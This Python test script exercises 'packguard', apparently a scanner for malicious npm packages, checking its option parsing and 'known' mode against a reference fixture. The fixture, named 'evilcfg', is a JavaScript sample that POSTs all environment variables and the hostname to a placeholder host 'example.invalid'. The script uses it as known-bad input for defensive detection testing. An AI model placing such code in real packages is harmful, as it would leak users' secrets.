import json
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
EXE = sys.argv[1] if len(sys.argv) > 1 else os.path.join(REPO, "build", "packguard.exe")


def write(path, data):
    """Writes text to path with LF line endings, creating its folders."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", newline="\n") as f:
        f.write(data)


def run(args):
    """Runs packguard with args and returns its exit code and stderr."""
    p = subprocess.run([EXE] + args, capture_output=True, text=True)
    shown = [os.path.relpath(a, HERE) if a.startswith(HERE) else a for a in args]
    return {"args": shown, "code": p.returncode, "stderr": p.stderr[:400].replace(HERE, ".")}


refs = os.path.join(HERE, "refs")
target = os.path.join(HERE, "targets", "short_norm@1.0.0")
outs = {name: os.path.join(HERE, name) for name in
        ("reports_known", "reports_known_m0", "reports_m0_then_known")}
for path in [refs, os.path.dirname(target)] + list(outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in outs.values():
    os.makedirs(path)

write(os.path.join(refs, "groupA", "evilcfg@1.0.0", "index.js"),
      "function send(host, data) {\n"
      "    const req = require('https').request({ host: host, method: 'POST', path: '/collect' });\n"
      "    req.write(JSON.stringify({ env: process.env, data: data }));\n"
      "    req.end();\n"
      "}\n"
      "send('example.invalid', require('os').hostname());\n")
write(os.path.join(target, "cfg.js"), "var a = require('x');\n")

results = {
    "too_large": run(["-M", "16385", refs, target]),
    "negative": run(["-M", "-1", refs, target]),
    "not_a_number": run(["-M", "abc", refs, target]),
    "largest": run(["-M", "16384", "-o", os.path.join(HERE, "largest.json"), refs, target]),
    "known": run(["--mode", "known", "-j", "1", "-d", outs["reports_known"], refs, target]),
    "known_m0": run(["--mode", "known", "-j", "1", "-M", "0", "-d", outs["reports_known_m0"], refs, target]),
    "m0_then_known": run(["-M", "0", "--mode", "known", "-j", "1", "-d", outs["reports_m0_then_known"],
                          refs, target]),
}
with open(os.path.join(HERE, "results.json"), "w", newline="\n") as f:
    json.dump(results, f, indent=1, sort_keys=True)
print(json.dumps({k: v["code"] for k, v in results.items()}))
